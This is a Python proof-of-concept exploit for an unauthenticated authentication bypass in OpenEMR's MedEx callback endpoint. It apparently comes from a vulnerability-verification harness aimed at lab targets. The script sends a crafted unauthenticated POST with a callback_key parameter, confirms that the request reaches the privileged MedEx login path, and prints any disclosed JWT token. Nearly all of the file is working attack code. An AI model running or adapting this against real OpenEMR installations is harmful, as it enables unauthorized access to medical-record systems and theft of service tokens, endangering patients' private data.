#!/usr/bin/env python3
"""
CVE-2026-24898 — OpenEMR MedEx callback unauthenticated auth bypass / token disclosure.
Read/confirm-only. UNAUTHENTICATED: no login is performed.

Mechanism (GHSA-qwff-3mw7-7rc7, commit 8e4de59): library/MedEx/MedEx.php sets
$ignoreAuth=true and, when POST callback_key is present, calls MedEx->login() and echoes
the response as JSON. Without callback_key the endpoint returns "Not logged in:" (auth
path). The confirm is the unauthenticated bypass: supplying callback_key reaches the
privileged MedEx login path (HTTP 200, no "Not logged in"). If a MedEx service is
configured, the response additionally contains a "token" (JWT) — disclosed here if present.

Interface matches run_poc.py: --target --user --password --site --probe-file.

Exit: 0 = bypass confirmed (unauth reaches MedEx login path; token disclosed if present),
      2 = not confirmed, 3 = environment error.
"""
import argparse, sys
import requests
requests.packages.urllib3.disable_warnings()

ENDPOINT = "/library/MedEx/MedEx.php"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", default="amender_probe")
    args = ap.parse_args()

    base = args.target.rstrip("/")
    url = f"{base}{ENDPOINT}"
    print(f"[*] Target: {base}  (UNAUTHENTICATED — MedEx callback bypass)")

    s = requests.Session()
    # 1) Baseline: no callback_key -> expect the auth-blocked "Not logged in" path.
    try:
        base_resp = s.get(url, params={"site": args.site}, timeout=30, verify=False)
    except requests.RequestException as e:
        print(f"[!] Connection error: {e}", file=sys.stderr)
        sys.exit(3)
    baseline_blocked = "not logged in" in base_resp.text.lower()
    print(f"[*] Baseline (no callback_key): HTTP {base_resp.status_code}, "
          f"blocked={'yes' if baseline_blocked else 'no'}")

    # 2) Supply callback_key unauthenticated -> should reach MedEx login path.
    try:
        r = s.post(url, params={"site": args.site},
                   data={"callback_key": args.probe_file},
                   headers={"Content-Type": "application/x-www-form-urlencoded"},
                   timeout=30, verify=False)
    except requests.RequestException as e:
        print(f"[!] Connection error: {e}", file=sys.stderr)
        sys.exit(3)

    body = r.text or ""
    low = body.lower()
    print(f"[*] callback_key request: HTTP {r.status_code}, len={len(body)}")

    # Full token disclosure (only when a MedEx service is configured).
    if r.status_code == 200 and '"token"' in low or '"token":' in low or "token" in low and "jwt" in low:
        print("[+] CONFIRMED: MedEx token DISCLOSED to an unauthenticated request.")
        print(f"    response (first 200): {body[:200]}")
        sys.exit(0)

    # Auth-bypass reachability: callback_key flips the handler off the 'Not logged in' path.
    processed = (r.status_code == 200) and ("not logged in" not in low)
    if processed and baseline_blocked:
        print("[+] CONFIRMED: unauthenticated auth bypass — callback_key reaches the "
              "privileged MedEx login path (no auth, no 'Not logged in').")
        print(f"    (No JWT present: MedEx service not configured on this lab target — "
              f"token disclosure would occur on a configured deployment.)")
        print(f"    response (first 120): {body[:120]!r}")
        sys.exit(0)

    print("[-] Not confirmed (endpoint did not exhibit the unauthenticated bypass).")
    sys.exit(2)


if __name__ == "__main__":
    main()
